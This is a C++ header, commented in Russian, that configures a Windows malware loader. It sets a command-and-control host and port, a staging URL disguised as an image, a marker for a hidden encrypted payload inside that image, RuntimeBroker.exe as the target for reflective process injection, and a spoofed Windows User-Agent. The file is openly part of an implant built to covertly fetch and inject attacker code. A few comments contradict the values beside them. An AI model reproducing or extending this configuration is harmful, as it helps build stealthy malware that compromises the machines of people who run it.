#pragma once
#include <windows.h>
#include <winhttp.h>

// ---------------------------------------------------------------------------
// Статическая конфигурация лоадера.
//
// ВНИМАНИЕ: этот файл ГЕНЕРИРУЕТСЯ скриптом build.py из config.h.in.
//            Редактируй config.h.in, а не этот файл.
//            Значения подставляются на этапе сборки: python build.py --host ... --port ...
// ---------------------------------------------------------------------------

// C2 (совпадает с listener'ом в server2)
static const wchar_t* C2_HOST     = L"192.168.0.104";
static const INTERNET_PORT C2_PORT = 8443;

// Протокол: true = HTTPS, false = HTTP
static const bool C2_SECURE       = false;

// Эндпоинт стейджинга на сервере (server2: mux.HandleFunc("/img/logo.jpg", stage.Handler))
static const wchar_t* STAGE_PATH   = L"/img/5f314249.jpg";

// Маркер в картинке, после которого лежит base64-JSON {key,iv,blob}
static const char* PAYLOAD_MARKER  = "Photoshop 3";

// Целевой процесс для reflective-инъекции.
// explorer.exe есть всегда в пользовательской сессии; RuntimeBroker.exe
// отсутствует на части редакций Windows.
static const wchar_t* TARGET_PROCESS = L"RuntimeBroker.exe";

// User-Agent для HTTP-запросов (переопределяет дефолт в network.cpp, если задан)
static const wchar_t* USER_AGENT    = L"Microsoft-Windows/10.0.19041";
